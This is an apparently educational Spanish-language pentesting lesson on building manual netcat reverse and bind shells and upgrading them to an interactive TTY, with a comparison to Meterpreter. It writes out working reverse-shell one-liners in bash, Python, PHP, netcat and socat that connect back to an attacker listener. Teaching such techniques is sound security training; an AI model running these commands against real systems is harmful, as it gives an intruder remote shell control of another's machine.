# 🐚 Shells manuales y estabilización

<img src="../0-assets/02-netcat-shell.svg" alt="Reverse shell con netcat" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Montar reverse y bind shells con netcat
- Escribir reverse shells en varios lenguajes
- Estabilizar una shell a una TTY interactiva
- Entender la diferencia con las sesiones de Metasploit

---

## 📚 La shell reversa con netcat

Sin Metasploit, montas la shell tú mismo. En **tu** máquina, escuchas:

```bash
# Atacante: listener
nc -lvnp 4444
```

En el **objetivo** (vía una vulnerabilidad), ejecutas una reverse shell que conecta a ti:

```bash
# Objetivo: conecta de vuelta
bash -i >& /dev/tcp/192.168.56.1/4444 0>&1
```

Cuando se ejecuta, tu netcat recibe la shell. La **reversa** evade el firewall de entrada (semana 13).

---

## 🗂️ Reverse shells en varios lenguajes

No siempre hay `bash`. Según el entorno:

```bash
# Bash
bash -i >& /dev/tcp/IP/4444 0>&1

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("IP",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'

# PHP
php -r '$s=fsockopen("IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Netcat (si tiene -e)
nc -e /bin/sh IP 4444

# PowerShell (Windows): reverse TCP con System.Net.Sockets
```

> 💡 **PayloadsAllTheThings** y **revshells.com** recopilan reverse shells para cada lenguaje y las generan con tu IP y puerto.

---

## 📺 El problema de la shell «tonta»

La shell que recibe netcat es **limitada**: sin autocompletado, sin historial, sin `Ctrl+C` (lo mata todo), sin `sudo` interactivo, sin editores. Hay que **mejorarla** a una TTY completa.

---

## 🔼 Estabilizar a TTY

El método clásico:

```bash
# 1. En la shell del objetivo, lanzar una pseudo-TTY con Python
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. Ctrl+Z para suspender netcat
# 3. En tu máquina:
stty raw -echo; fg

# 4. De vuelta en la shell del objetivo:
export TERM=xterm
```

Ahora tienes `Ctrl+C`, historial, autocompletado y editores. Alternativas: `script /dev/null`, `socat` (TTY completa de un lado a otro).

```bash
# socat: TTY completa
# Atacante:
socat file:$(tty),raw,echo=0 tcp-listen:4444
# Objetivo:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:IP:4444
```

---

## 🔁 Manual vs Meterpreter

| | netcat/shell manual | Meterpreter |
| --- | --- | --- |
| Dependencia | Ninguna; está en todas partes | Requiere Metasploit |
| Detección | Menos firmas conocidas | Firmas conocidas por AV |
| Funciones | Las del sistema | Muchas integradas (download, hashdump) |
| Estabilidad | Hay que estabilizar a mano | Más robusta |

---

## ✅ Comprueba que entendiste

1. Escribe el comando de listener y el de reverse shell en bash.
2. ¿Por qué una shell de netcat es «tonta» y cómo la mejoras?
3. ¿Qué ventaja tiene una shell manual frente a Meterpreter?

[← Por qué manual](01-por-que-manual.md) · [Siguiente: Adaptar exploits →](03-adaptar-exploits.md)